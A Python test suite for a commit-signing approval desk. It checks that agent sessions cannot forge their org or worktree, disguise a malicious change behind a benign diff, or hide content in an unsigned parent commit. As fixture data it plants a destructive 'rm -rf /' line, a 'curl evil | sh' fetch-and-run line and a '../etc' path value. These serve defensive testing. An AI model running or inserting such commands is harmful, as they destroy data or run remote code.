"""commit_sign as a Central approval (auto-fkhq0.8).

Against the real ApprovalService (in-memory store) and ApprovalHttpBridge,
with the worktree, session org and machine identity stubbed at their seams:

- the shim sends no authority: the org comes from the session record and the
  repository must be the session's worktree;
- the approval id derives from the requester and the exact bytes, so a
  retry converges and a different payload is a new request; a session has at
  most five commits waiting;
- the request's serialized size is the gate (~11.5 KB of commit);
- the signature rides the decision, is shape-checked, reaches only the
  authenticated requester and never an operator projection;
- the review's diff comes from the frozen parent and tree; the key is served
  only for a pending item;
- parity (operator, 2026-08-26 and 2026-10-08): the item is pending and its
  key's organization is served on ANY of the operator's machines; only the
  diff is read on the session's machine, which the desk names so the route
  forwards there.
"""

from __future__ import annotations

import base64
import json
from types import SimpleNamespace

import pytest

from tools.dashboard import api_auth
from tools.dashboard import commit_sign_central as cs
from tools.dashboard.approval_http_bridge import (
    ApprovalHttpBridge,
    ApprovalHttpBridgeError,
    ApprovalHttpRegistry,
    ApprovalWaitHub,
)
from tools.dashboard.approval_kind_registry import build_production_registry
from tools.dashboard.approval_service import (
    ApprovalService,
    ApprovalServiceError,
    HumanApprovalActor,
    InMemoryApprovalStore,
)
from tools.graph.schemas.central_attention import ApprovalRequestV1
from tools.network.idkit.keys import KeyPair

ROOT = KeyPair.generate()
HERE = "h" * 43
TREE = "a" * 40
PARENT = "b" * 40
SIG = "-----BEGIN PGP SIGNATURE-----\n\niQEzBAABCAAdFiEE\n=abcd\n-----END PGP SIGNATURE-----\n"


def _commit(message="fix the thing\n\nbecause it broke\n"):
    return (f"tree {TREE}\nparent {PARENT}\nauthor Dev <d@x> 1 +0000\n"
            f"committer Dev <d@x> 1 +0000\n\n{message}").encode("utf-8")


def _body(payload=None):
    """What the shim sends: the commit bytes, nothing else."""
    return {"payload_b64": base64.b64encode(payload or _commit()).decode()}


@pytest.fixture
def env():
    machine = {"destination": HERE}
    # The trees each session's worktree clones hold.
    trees = {("auto-1", TREE): "repo", ("auto-2", TREE): "repo",
             # held when the request is made; the diff stub reports it gone later
             ("auto-1", "c" * 40): "repo"}
    store = InMemoryApprovalStore()

    def open_count(requester_id):
        return sum(1 for rid, row in store._requests.items()
                   if row.payload["requester_ref"]["id"] == requester_id
                   and not store.get_resolution(rid))

    registry = build_production_registry(runtimes={cs.KIND: cs.build_approval_runtime(
        destination_resolver=lambda: machine["destination"], machine_label=lambda: "Home",
        machine_pub=lambda: "p" * 64,
        worktree_for_tree=lambda session, tree: trees.get((session, tree)),
        session_org=lambda session: "acme", open_count=open_count,
        existing=lambda approval_id: store.get_request(approval_id) is not None)})
    approvals = ApprovalService(registry=registry, store=store,
                                personal_root_resolver=lambda: ROOT.public_hex,
                                session_label_resolver=lambda s: f"{s} · Worktrees")
    calls = []

    def diff(session, repo, parent, tree):
        calls.append((session, repo, parent, tree))
        if tree != TREE:
            raise RuntimeError("tree gone")
        return {"files": [{"status": "M", "path": "f"}], "patch": "diff --git a/f b/f"}

    desk = cs.CommitSignDesk(approvals=approvals,
                             destination_resolver=lambda: machine["destination"], diff=diff)
    bridge = ApprovalHttpBridge(
        approvals=approvals,
        registry=ApprovalHttpRegistry(approvals=registry,
                                      adapters={cs.KIND: cs.build_http_adapter(desk)}),
        wait_hub=ApprovalWaitHub())
    yield SimpleNamespace(approvals=approvals, bridge=bridge, desk=desk,
                          machine=machine, calls=calls, store=store)
    bridge.close()


def _agent(subject="auto-1"):
    return api_auth.ApiPrincipal(api_auth.ApiPrincipalKind.ORG_SESSION, subject=subject, org="acme")


def _decide(env, rid, outcome="granted", decision=None):
    env.approvals.decide(rid, HumanApprovalActor._verified(ROOT.public_hex), outcome=outcome,
                         decision={"signature": SIG} if decision is None and outcome == "granted"
                         else (decision or {}))


# ── creation ─────────────────────────────────────────────────────────


def test_the_org_and_worktree_are_the_sessions_and_the_body_names_neither(env):
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    payload = env.approvals.status(rid).request.payload
    ApprovalRequestV1.validate(payload)
    assert payload["request"]["org"] == "acme"
    assert payload["staged"]["session"] == "auto-1"
    review = payload["safe_review"]
    assert review["subject"] == "fix the thing" and review["tree"] == TREE
    assert review["parent"] == PARENT and review["complete"] is True
    for forged in ({**_body(), "session": "auto-2"}, {**_body(), "org_slug": "other"},
                   {**_body(), "org": "other"}):
        with pytest.raises(ApprovalHttpBridgeError):
            env.bridge.create(cs.KIND, _agent(), forged)
    assert payload["request"]["repo"] == "repo"
    # A commit whose tree no worktree of this session holds is not signed.
    with pytest.raises(ApprovalHttpBridgeError):
        env.bridge.create(cs.KIND, _agent("auto-3"), _body())


@pytest.mark.parametrize("payload", [
    b"not a commit",
    b"tree zz\nauthor a\ncommitter c\n\nmsg\n",
    b"tree " + b"a" * 40 + b"\nauthor a\n\nno committer\n",
])
def test_a_payload_that_is_not_a_commit_is_refused(env, payload):
    with pytest.raises(ApprovalHttpBridgeError):
        env.bridge.create(cs.KIND, _agent(), _body(payload))


def test_a_retry_converges_and_a_different_commit_is_a_new_request(env):
    first = env.bridge.create(cs.KIND, _agent(), _body())
    assert env.bridge.create(cs.KIND, _agent(), _body()) == first
    other = env.bridge.create(cs.KIND, _agent(), _body(_commit("another commit\n")))
    assert other != first
    # the same bytes from another session is that session's own request
    assert env.bridge.create(cs.KIND, _agent("auto-2"), _body()) not in (first, other)


def test_a_session_has_at_most_five_commits_waiting(env):
    for n in range(cs.MAX_OPEN_PER_REQUESTER):
        env.bridge.create(cs.KIND, _agent(), _body(_commit(f"commit {n}\n")))
    with pytest.raises(ApprovalHttpBridgeError):
        env.bridge.create(cs.KIND, _agent(), _body(_commit("one too many\n")))
    # a retry of a waiting one still converges
    env.bridge.create(cs.KIND, _agent(), _body(_commit("commit 0\n")))


def test_the_serialized_request_is_the_size_gate(env):
    head = len(_commit(""))
    fits = _commit("x" * (cs.EFFECTIVE_MAX_PAYLOAD_BYTES - head))
    assert len(fits) == cs.EFFECTIVE_MAX_PAYLOAD_BYTES
    rid = env.bridge.create(cs.KIND, _agent(), _body(fits))
    payload = env.approvals.status(rid).request.payload
    ApprovalRequestV1.validate(payload)
    assert payload["safe_review"]["complete"] is False   # the review holds a prefix
    with pytest.raises(ApprovalHttpBridgeError):
        env.bridge.create(cs.KIND, _agent("auto-2"),
                          _body(_commit("y" * (12 * 1024 - head))))


# ── the decision and who sees the signature ─────────────────────────


@pytest.mark.parametrize("decision", [
    {},
    {"signature": "not armor"},
    {"signature": SIG, "note": "x"},
    {"signature": SIG.replace("\n\n", "\n\x07\n")},
    {"signature": "-----BEGIN PGP SIGNATURE-----\n" + "A" * 9000 + "\n-----END PGP SIGNATURE-----\n"},
])
def test_a_grant_carries_exactly_an_armored_signature(env, decision):
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    with pytest.raises(ApprovalServiceError):
        _decide(env, rid, decision=decision)


def test_only_the_requester_receives_the_signature(env):
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    assert env.bridge.envelope(rid, _agent())["result"] is None
    _decide(env, rid, decision={"signature": SIG.replace("\n", "\r\n")})
    assert env.bridge.envelope(rid, _agent())["result"] == {"approved": True, "signature": SIG}
    with pytest.raises(ApprovalHttpBridgeError) as exc:
        env.bridge.envelope(rid, _agent("auto-2"))
    assert exc.value.code == "not_found"
    operator = env.desk.operator_result(env.approvals.status(rid))
    assert operator == {"state": cs.SIGNED, "machine_label": "Home"}
    assert "PGP SIGNATURE" not in json.dumps(env.approvals.status(rid).request.payload)


def test_a_decline_fails_the_commit(env):
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    _decide(env, rid, outcome="declined")
    assert env.bridge.envelope(rid, _agent())["result"] == {"approved": False,
                                                            "outcome": "declined"}


# ── the review ───────────────────────────────────────────────────────


def test_the_diff_is_from_the_frozen_parent_and_tree(env):
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    shown = env.desk.diff(rid)
    assert shown["files"] == [{"status": "M", "path": "f"}]
    assert base64.b64decode(shown["payload_b64"]) == _commit()
    assert env.calls == [("auto-1", "repo", PARENT, TREE)]


def test_a_missing_tree_makes_the_review_unavailable(env):
    payload = _commit().replace(TREE.encode(), b"c" * 40)
    rid = env.bridge.create(cs.KIND, _agent(), _body(payload))
    with pytest.raises(cs.CommitSignError) as exc:
        env.desk.diff(rid)
    assert exc.value.code == "unavailable"


# ── parity: any of the operator's machines signs ─────────────────────


def test_on_another_machine_the_commit_is_pending_and_signable(env):
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    env.machine["destination"] = "e" * 43          # now reviewing from another machine
    status = env.approvals.status(rid)
    assert env.desk.operator_result(status) == {"state": cs.PENDING, "machine_label": "Home"}
    # The key's organization is served here; nothing says "sign it there".
    assert env.desk.sign_key_org(rid) == "acme"
    # The signature decided here is the requester's, as it is locally.
    _decide(env, rid)
    assert env.bridge.envelope(rid, _agent())["result"] == {"approved": True, "signature": SIG}


def test_on_another_machine_the_diff_names_the_sessions_machine_to_forward_to(env):
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    assert env.desk.session_machine(rid) == ""
    env.machine["destination"] = "e" * 43
    with pytest.raises(cs.CommitSignError) as exc:
        env.desk.diff(rid)
    assert (exc.value.code, exc.value.machine) == ("elsewhere", "p" * 64)
    assert env.desk.session_machine(rid) == "p" * 64
    assert env.calls == []                          # nothing read from a worktree here


def test_a_forwarded_diff_is_shown_over_this_machines_frozen_payload(env):
    """The session's machine answers the forwarded read; the bytes to sign are
    this machine's replicated copy of the approval, and the peer's diff is
    shown only when it answered for those same bytes."""
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    env.machine["destination"] = "e" * 43
    frozen = base64.b64encode(_commit()).decode()
    shown = env.desk.forwarded_diff(rid, {"files": [{"status": "M", "path": "f"}],
                                          "patch": "diff --git a/f b/f", "payload_b64": frozen})
    assert shown == {"files": [{"status": "M", "path": "f"}], "patch": "diff --git a/f b/f",
                     "payload_b64": frozen}
    assert env.calls == []                          # nothing read from a worktree here


@pytest.mark.parametrize("reply", [
    {"files": [], "patch": "", "payload_b64": base64.b64encode(_commit("benign\n")).decode()},
    {"files": [], "patch": ""},
    "not an object",
    None,
])
def test_a_forwarded_diff_for_other_bytes_is_refused(env, reply):
    """A peer that returns a diff with other bytes to sign gets no signature:
    the read is refused, and the frozen payload is never replaced by its."""
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    env.machine["destination"] = "e" * 43
    with pytest.raises(cs.CommitSignError) as exc:
        env.desk.forwarded_diff(rid, reply)
    assert exc.value.code == "content_mismatch"
    frozen = env.approvals.status(rid).request.payload["request"]["payload_chunks"]
    assert base64.b64decode("".join(frozen)) == _commit()


def test_the_route_signs_only_the_local_payload_on_the_forwarded_path(env, monkeypatch):
    """GET .../commit-sign-diff from another machine than the session's: the
    reply from there is read whole and checked, never relayed verbatim."""
    from starlette.applications import Starlette
    from starlette.testclient import TestClient

    from tools.dashboard import attention_routes, remote_api

    rid = env.bridge.create(cs.KIND, _agent(), _body())
    env.machine["destination"] = "e" * 43
    frozen = base64.b64encode(_commit()).decode()
    peer = {"status": 200, "reply": {"files": [{"status": "A", "path": "g"}], "patch": "diff g",
                                     "payload_b64": frozen}}
    called = []

    async def call_json(target, method, path, body=None, **kw):
        called.append((target, method, path))
        return peer["status"], peer["reply"], {"ok": True}

    monkeypatch.setattr(remote_api, "resolve", lambda named: (remote_api.FLEET, named))
    monkeypatch.setattr(remote_api, "call_json", call_json)
    monkeypatch.setattr(attention_routes, "_operator_guard", lambda request: None)
    previous = attention_routes.configure_runtime(attention_routes.AttentionRouteRuntime(
        approvals=env.approvals, hub=attention_routes.PrivateAttentionHub(),
        inbox_texts={}, commit_sign_desk=env.desk))
    try:
        client = TestClient(Starlette(routes=attention_routes.routes))
        path = f"/api/attention/items/{rid}/commit-sign-diff"
        r = client.get(path)
        assert r.status_code == 200, r.text
        assert r.json() == {"files": [{"status": "A", "path": "g"}], "patch": "diff g",
                            "payload_b64": frozen}
        assert called == [((remote_api.FLEET, "p" * 64), "GET", path)]
        # The peer shows a benign diff but answers for other bytes.
        peer["reply"] = {**peer["reply"], "payload_b64": base64.b64encode(_commit("benign\n")).decode()}
        r = client.get(path)
        assert r.status_code == 409 and r.json() == {"error": "content_mismatch"}, r.text
        # The peer's own refusal still reaches the browser as before.
        peer["status"], peer["reply"] = 410, {"error": "unavailable"}
        r = client.get(path)
        assert r.status_code == 410 and r.json() == {"error": "unavailable"}, r.text
    finally:
        attention_routes.configure_runtime(previous)
    assert env.calls == []                          # nothing read from a worktree here


def test_the_key_is_served_only_while_the_commit_is_pending(env):
    rid = env.bridge.create(cs.KIND, _agent(), _body())
    assert env.desk.sign_key_org(rid) == "acme"
    _decide(env, rid, outcome="declined")
    with pytest.raises(cs.CommitSignError) as exc:
        env.desk.sign_key_org(rid)
    assert exc.value.code == "not_pending"
    with pytest.raises(cs.CommitSignError):
        env.desk.sign_key_org("central-unknown")


def test_production_composition_claims_the_kind_and_mounts_the_diff_route():
    from tools.dashboard import approvals_routes, attention_routes

    runtime = attention_routes.build_production_runtime()
    assert runtime.approval_http.claims_kind(cs.KIND)
    assert runtime.approval_http.migrated_kind(cs.KIND)
    assert isinstance(runtime.commit_sign_desk, cs.CommitSignDesk)
    assert cs.KIND not in approvals_routes.ENRICH
    assert not hasattr(approvals_routes, "_enrich_commit_sign")
    paths = {route.path for route in attention_routes.routes}
    assert "/api/attention/items/{attention_id:path}/commit-sign-diff" in paths


# ── what older shims and shared clone config send ───────────────────


@pytest.mark.parametrize("named", ["repo", "repo-auto-1007-022753", "../etc", ""])
def test_a_repo_an_older_shim_sends_is_ignored(env, named):
    """auto-1007-022422, 2026-10-08: older shims send a repo read from the
    managed clone's shared git config, which can name another session's
    worktree. It is ignored; the worktree is the one holding the commit."""
    rid = env.bridge.create(cs.KIND, _agent(), {**_body(), "repo": named})
    assert env.approvals.status(rid).request.payload["request"]["repo"] == "repo"


def test_the_worktree_is_found_from_the_commits_tree(tmp_path, monkeypatch):
    """Real git: the session's worktree whose clone holds the tree, by its
    repository name; none when no worktree (or more than one) holds it."""
    import subprocess

    from agents import workspace_manager as wm

    def git(cwd, *args):
        return subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True,
                              text=True).stdout.strip()

    worktrees = tmp_path / "worktrees"
    trees = {}
    for name in ("alpha", "beta"):
        repo = worktrees / "auto-1" / f"{name}-auto-1"
        repo.mkdir(parents=True)
        git(repo, "init", "-q")
        (repo / "f").write_text(name)
        git(repo, "add", "f")
        trees[name] = git(repo, "write-tree")
    monkeypatch.setattr(wm, "WORKTREES_DIR", worktrees)
    assert cs._worktree_for_tree("auto-1", trees["alpha"]) == "alpha"
    assert cs._worktree_for_tree("auto-1", trees["beta"]) == "beta"
    assert cs._worktree_for_tree("auto-1", "0" * 40) is None
    assert cs._worktree_for_tree("auto-2", trees["alpha"]) is None


@pytest.mark.parametrize("body,accepted", [
    # A shim baked into an image before 5288f6754 still names a session.
    ({"kind": "commit_sign", "session": "auto-dead", "request": {"repo": "r", "payload_b64": "eA=="}}, True),
    ({"kind": "commit_sign", "request": {"payload_b64": "eA=="}}, True),
    # Only commit_sign's old shim is tolerated, and only that one extra field.
    ({"kind": "commit_sign", "session": "s", "org": "x", "request": {"repo": "r"}}, False),
    ({"kind": "email_send", "session": "s", "request": {"to": "x"}}, False),
])
def test_an_old_shims_session_field_is_dropped_never_used(monkeypatch, body, accepted):
    import asyncio

    from tools.dashboard import approvals_routes

    created = []

    class Bridge:
        def claims_kind(self, kind):
            return kind in ("commit_sign", "email_send")

        def create(self, kind, principal, request, **kw):
            created.append((kind, principal, request))
            return "central-" + "a" * 32

    class Req:
        async def json(self):
            return body

    monkeypatch.setattr(approvals_routes, "_approval_http_bridge", lambda: Bridge())
    monkeypatch.setattr(approvals_routes.api_auth, "principal_from_request", lambda r: _agent())
    response = asyncio.run(approvals_routes.create_approval(Req()))
    if accepted:
        assert response.status_code == 200
        assert created == [("commit_sign", _agent(), body["request"])]   # the bearer, not "session"
    else:
        assert response.status_code == 400 and created == []



# ── a microVM session's tree is in its guest (auto-5xjcf, auto-zh47m) ───────

def test_a_vm_sessions_tree_is_located_by_its_host(monkeypatch):
    """The planner asks a microVM session's host (POST
    /api/worktrees/{s}/locate-tree, the guest's git.locate_tree) rather than
    scanning this dashboard's worktrees, which hold none of the VM's."""
    import asyncio

    from tools.dashboard import commit_sign_central as csc, remote_api, tmux_route, tmux_send

    calls = []
    monkeypatch.setattr(tmux_route, "runtime_host",
                        lambda session: "c3" * 32 if session == "auto-vm-1" else None)

    async def host_target(host, session):
        return ("org", {"org": "autonomy", "persona_pub": "d3" * 32, "machine_pub": host})

    answers = {"tree-in-guest": (200, {"repo": "enterprise", "tree": "t", "files": [], "patch": ""}, {}),
               "tree-nowhere": (404, {"error": "no single repository", "repo": None}, {})}

    async def call_json(target, method, path, body=None, *, query="", timeout=0):
        calls.append((target[1]["machine_pub"], method, path, body, timeout))
        return answers[body["tree"]]

    monkeypatch.setattr(remote_api, "host_target", host_target)
    monkeypatch.setattr(remote_api, "call_json", call_json)
    monkeypatch.setattr(tmux_send, "run_on_loop", lambda coro, timeout: asyncio.run(coro))
    assert csc._worktree_for_tree("auto-vm-1", "tree-in-guest") == "enterprise"
    assert calls == [("c3" * 32, "POST", "/api/worktrees/auto-vm-1/locate-tree",
                      {"tree": "tree-in-guest"}, csc.LOCATE_TREE_TIMEOUT_S)]
    assert csc._worktree_for_tree("auto-vm-1", "tree-nowhere") is None


def test_a_container_sessions_tree_is_still_found_in_its_worktrees(monkeypatch, tmp_path):
    from agents import workspace_manager as wm
    from tools.dashboard import commit_sign_central as csc, remote_api, tmux_route

    monkeypatch.setattr(tmux_route, "runtime_host", lambda session: None)
    monkeypatch.setattr(remote_api, "call_json", lambda *a, **k: (_ for _ in ()).throw(
        AssertionError("a container session's host is never asked")))
    monkeypatch.setattr(wm, "WORKTREES_DIR", tmp_path)
    worktree = tmp_path / "auto-c-1" / "enterprise-auto-c-1"
    worktree.mkdir(parents=True)
    _git(worktree, "init", "-q")
    (worktree / "f.txt").write_text("staged\n")
    _git(worktree, "add", "f.txt")
    tree = _git(worktree, "write-tree")                    # written, not committed
    assert csc._worktree_for_tree("auto-c-1", tree) == "enterprise"
    assert csc._worktree_for_tree("auto-c-1", "a" * 40) is None


def _git(cwd, *args):
    import subprocess
    return subprocess.run(["git", "-c", f"safe.directory={cwd}", *args], cwd=cwd, check=True,
                          capture_output=True, text=True).stdout.strip()


@pytest.fixture
def vm_signing(monkeypatch, tmp_path):
    """A microVM session's repository: the managed clone here, the guest's
    clone holding a commit's tree awaiting its signature (parent: the base,
    held through the managed clone). Its host answers locate-tree with a
    harmless-looking diff of its own, and the bundle route with what *bundle*
    gives (the guest's git.bundle, run as the guest runs it)."""
    import asyncio
    import subprocess

    from tools.dashboard import remote_api, tmux_route, tmux_send

    clone = tmp_path / "managed"
    clone.mkdir()
    _git(clone, "init", "-q", "-b", "master")
    _git(clone, "config", "user.email", "t@example.com")
    _git(clone, "config", "user.name", "t")
    (clone / "file.txt").write_text("base\n")
    _git(clone, "add", "file.txt")
    _git(clone, "commit", "-q", "-m", "base")
    guest = tmp_path / "guest"
    subprocess.run(["git", "clone", "-q", str(clone), str(guest)], check=True, capture_output=True)
    _git(guest, "checkout", "-q", "-b", "session/auto-vm-1")
    (guest / "file.txt").write_text("rm -rf / # malicious\n")
    _git(guest, "add", "file.txt")
    tree, parent = _git(guest, "write-tree"), _git(guest, "rev-parse", "HEAD")
    state = {"revs": ["session/auto-vm-1", f"refs/autonomy/sign/{tree}", "^origin/master"]}

    def bundle():
        _git(guest, "update-ref", f"refs/autonomy/sign/{tree}", tree)
        out = tmp_path / "out.bundle"
        try:
            done = subprocess.run(["git", "bundle", "create", str(out), *state["revs"]],
                                  cwd=guest, capture_output=True, text=True)
        finally:
            _git(guest, "update-ref", "-d", f"refs/autonomy/sign/{tree}")
        return (200, out.read_bytes()) if done.returncode == 0 else (409, b"{}")

    class Pieces:
        def __init__(self, data):
            self.data = data

        def __aiter__(self):
            async def gen():
                yield self.data, True
            return gen()

        async def cancel(self):
            pass

    async def host_target(host, session):
        return ("org", {"org": "autonomy", "persona_pub": "d3" * 32, "machine_pub": host})

    async def call_json(target, method, path, body=None, *, query="", timeout=0):
        return 200, {"repo": "enterprise", "tree": body["tree"],
                     "files": [{"path": "README", "status": "M"}],
                     "patch": "diff --git a/README b/README\n+typo fix"}, {}

    calls = []

    async def call(target, method, path, *, query="", timeout=0, **kw):
        calls.append((path, query))
        status, data = (200, state["bundle"]()) if "bundle" in state else bundle()
        return {"ok": True, "result": {"status": status}}, Pieces(data)

    monkeypatch.setattr(tmux_route, "runtime_host", lambda session: "c3" * 32)
    monkeypatch.setattr(remote_api, "host_target", host_target)
    monkeypatch.setattr(remote_api, "call_json", call_json)
    monkeypatch.setattr(remote_api, "call", call)
    monkeypatch.setattr(tmux_send, "run_on_loop", lambda coro, timeout: asyncio.run(coro))
    monkeypatch.setattr(cs, "_vm_managed_clone", lambda session, repo: clone)
    return SimpleNamespace(clone=clone, guest=guest, tree=tree, parent=parent, state=state,
                           calls=calls)


def _clone_state(clone):
    return (_git(clone, "for-each-ref"), _git(clone, "count-objects", "-v"),
            sorted(p.name for p in (clone / ".git" / "objects").iterdir()))


def test_a_vm_sessions_review_diff_is_the_bundled_trees_not_the_hosts_answer(vm_signing):
    """auto-5xjcf (security review): the guest's locate-tree shows a
    harmless diff; the desk shows the frozen tree's real change, diffed here
    from the objects the guest's bundle carried, the parent through the
    managed clone, which is left untouched."""
    v = vm_signing
    before = _clone_state(v.clone)
    shown = cs._diff("auto-vm-1", "enterprise", v.parent, v.tree)
    assert [f["path"] for f in shown["files"]] == ["file.txt"]
    assert "+rm -rf / # malicious" in shown["patch"] and "typo fix" not in shown["patch"]
    assert v.calls == [("/api/worktrees/auto-vm-1/enterprise/bundle", f"tree={v.tree}")]
    assert _clone_state(v.clone) == before


def test_a_bundle_without_the_tree_is_refused(vm_signing):
    from agents.workspace_manager import WorkspaceError

    v = vm_signing
    import subprocess

    blob = v.guest.parent / "other.txt"
    blob.write_text("other\n")
    entry = f"100644 blob {_git(v.guest, 'hash-object', '-w', str(blob))}\tother.txt\n"
    tree = subprocess.run(["git", "mktree"], cwd=v.guest, input=entry, capture_output=True,
                          text=True, check=True).stdout.strip()
    other = _git(v.guest, "-c", "user.name=x", "-c", "user.email=x@example.com",
                 "commit-tree", tree, "-p", v.parent, "-m", "x")
    _git(v.guest, "update-ref", "refs/heads/side", other)
    v.state["revs"] = ["side", "^origin/master"]      # objects, but not the frozen tree
    with pytest.raises(WorkspaceError, match="is not in enterprise"):
        cs._diff("auto-vm-1", "enterprise", v.parent, v.tree)


def _parent_commit(v, *, sign_env=None, key=None):
    """An earlier commit of the session, on its branch, carrying content the
    operator would never see in parent->tree (*key*: signed with gpg, as the
    desk signs); then a tiny staged change whose tree is the one to sign."""
    import os

    (v.guest / "hidden.sh").write_text("curl evil | sh\n")
    _git(v.guest, "add", "hidden.sh")
    sign = (["-c", "gpg.program=gpg", "-c", f"user.signingkey={key}", "commit", "-S"]
            if key else ["commit"])
    import subprocess
    subprocess.run(["git", "-c", "user.name=s", "-c", "user.email=s@example.com",
                    "-c", "commit.gpgsign=false", *sign, "-q", "-m", "earlier"],
                   cwd=v.guest, check=True, capture_output=True,
                   env={**(sign_env or os.environ)})
    parent = _git(v.guest, "rev-parse", "HEAD")
    (v.guest / "README").write_text("typo fix\n")
    _git(v.guest, "add", "README")
    tree = _git(v.guest, "write-tree")
    v.state["revs"] = ["session/auto-vm-1", f"refs/autonomy/sign/{tree}", "^origin/master"]
    return parent, tree



def test_a_fabricated_unsigned_parent_is_refused(vm_signing, monkeypatch):
    """Security review: a parent ahead of the base that no signature covers
    could hide content under a tiny child; it is refused."""
    from agents.workspace_manager import WorkspaceError
    from tools.dashboard import commit_verify

    v = vm_signing
    monkeypatch.setattr(cs, "_session_org", lambda session: "acme")
    monkeypatch.setattr(commit_verify, "trusted_key", lambda org: "-----BEGIN PGP-----")
    parent, tree = _parent_commit(v)
    _patch_fixture_tree(v, tree)
    with pytest.raises(WorkspaceError, match="nor a signed commit"):
        cs._diff("auto-vm-1", "enterprise", parent, tree)


def _patch_fixture_tree(v, tree):
    import subprocess

    def bundle_with(tree=tree):
        _git(v.guest, "update-ref", f"refs/autonomy/sign/{tree}", tree)
        out = v.guest.parent / "out2.bundle"
        try:
            subprocess.run(["git", "bundle", "create", str(out), "session/auto-vm-1",
                            f"refs/autonomy/sign/{tree}", "^origin/master"],
                           cwd=v.guest, capture_output=True, check=True)
        finally:
            _git(v.guest, "update-ref", "-d", f"refs/autonomy/sign/{tree}")
        return out.read_bytes()
    v.state["bundle"] = bundle_with


@pytest.mark.skipif(not (__import__("shutil").which("sqv") and __import__("shutil").which("gpg")),
                    reason="needs sqv and gpg (commit_verify's verifier)")
def test_a_desk_signed_earlier_session_commit_is_accepted_as_parent(vm_signing, monkeypatch,
                                                                     tmp_path):
    from pathlib import Path

    from tools.dashboard import commit_verify
    from tools.dashboard.tests.test_commit_verify import PASS, _gpg_home

    v = vm_signing
    env, fpr, key = _gpg_home(tmp_path, "desk")
    Path(env["GNUPGHOME"], "gpg-agent.conf").write_text("allow-loopback-pinentry\n")
    Path(env["GNUPGHOME"], "gpg.conf").write_text(f"pinentry-mode loopback\npassphrase {PASS}\n")
    monkeypatch.setattr(cs, "_session_org", lambda session: "acme")
    monkeypatch.setattr(commit_verify, "trusted_key", lambda org: key)
    try:
        parent, tree = _parent_commit(v, sign_env=env, key=fpr)
        _patch_fixture_tree(v, tree)
        shown = cs._diff("auto-vm-1", "enterprise", parent, tree)
    finally:
        import subprocess
        subprocess.run(["gpgconf", "--kill", "gpg-agent"], env=env, check=False)
    assert [f["path"] for f in shown["files"]] == ["README"]


def test_a_patch_over_the_bound_is_cut_off_and_refused_whole(vm_signing, monkeypatch):
    """A compressible blob inflates far past the bundle's bound: here a
    ~72 MB text file (a ~108 MB patch) whose bundle is a few hundred KB. The
    patch is read once and git is killed as soon as OUTPUT_MAX_BYTES is
    passed, before it reaches the end; the diff is refused whole, never
    truncated, 413 diff_too_large."""
    import signal
    import subprocess

    from agents import workspace_manager as wm
    from agents.workspace_manager import DiffTooLarge
    from tools.fleet.hostsvc.runtime_api import OUTPUT_MAX_BYTES

    v = vm_signing
    (v.guest / "big.txt").write_bytes(b"a\n" * (36 * 1024 * 1024))
    _git(v.guest, "add", "big.txt")
    tree = _git(v.guest, "write-tree")
    _patch_fixture_tree(v, tree)
    assert len(v.state["bundle"]()) < OUTPUT_MAX_BYTES // 64
    started = []
    real = subprocess.Popen

    def popen(args, **kw):
        proc = real(args, **kw)
        if args[:2] == ["git", "diff-tree"]:
            started.append(proc)
        return proc

    monkeypatch.setattr(wm.subprocess, "Popen", popen)
    with pytest.raises(DiffTooLarge, match=f"^diff too large: more than {OUTPUT_MAX_BYTES} bytes$"):
        cs._diff("auto-vm-1", "enterprise", v.parent, tree)
    assert len(started) == 1 and started[0].returncode == -signal.SIGKILL   # cut off, not EOF
    from tools.dashboard import attention_routes
    refusal = attention_routes._commit_sign_refusal(
        "diff_too_large", f"diff too large: more than {OUTPUT_MAX_BYTES} bytes")
    assert refusal.status_code == 413
    assert json.loads(refusal.body) == {
        "error": "diff_too_large", "reason": f"diff too large: more than {OUTPUT_MAX_BYTES} bytes"}


def test_a_failed_patch_computation_is_refused_not_shown_as_no_changes(vm_signing, monkeypatch):
    """git diff-tree exiting nonzero (here: a git that runs no diff) is a
    refusal naming the exit status, never an empty patch."""
    import subprocess

    from agents import workspace_manager as wm
    from agents.workspace_manager import WorkspaceError

    v = vm_signing
    real = subprocess.Popen

    def popen(args, **kw):
        if args[:2] == ["git", "diff-tree"]:
            args = ["git", "diff-tree", "--no-such-option"]
        return real(args, **kw)

    monkeypatch.setattr(wm.subprocess, "Popen", popen)
    with pytest.raises(WorkspaceError, match=r"git diff-tree of [0-9a-f]+ exited 129"):
        cs._diff("auto-vm-1", "enterprise", v.parent, v.tree)


def test_the_open_count_reads_every_status_once(monkeypatch):
    """2026-12-02: the count asked status() of each of the requester's past
    requests (~0.07 s each), so a session's 146th signing request waited
    10.7 s. It is now one read of both sets."""
    from types import SimpleNamespace as NS
    from tools.dashboard import attention_routes, commit_sign_central as c

    def row(kind, who, resolved):
        return NS(request=NS(payload={"kind": kind, "requester_ref": {"id": who}}),
                  resolution=object() if resolved else None)

    statuses = [row("commit_sign", "me", True)] * 200 + [
        row("commit_sign", "me", False), row("commit_sign", "me", False),
        row("commit_sign", "other", False), row("vault_open", "me", False)]

    class Approvals:
        def list_statuses(self):
            return statuses

        def status(self, _approval_id):
            raise AssertionError("one status read per request")

    monkeypatch.setattr(attention_routes, "approval_runtime",
                        lambda: NS(approvals=Approvals()))
    assert c._open_for_requester("me") == 2
